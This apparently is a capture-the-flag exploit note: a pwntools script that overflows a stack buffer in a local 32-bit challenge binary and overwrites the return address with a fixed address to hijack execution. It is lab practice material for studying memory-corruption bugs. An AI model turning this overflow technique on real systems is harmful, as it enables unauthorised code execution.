


![Pasted image 20260506152139.png](<../pictures/Pasted image 20260506152139.png>)

exp:

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./a_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-2.23.so")
context(arch='i386',os='linux',log_level='debug')

context.binary = exe


def conn():
    return process([exe.path])


def main():
    r = conn()

    payload=b'a'*(0x28+0x4)+p32(0x80485CB)
    r.sendlineafter(b'Please enter your string: ',payload)

    r.interactive()


if __name__ == "__main__":
    main()

```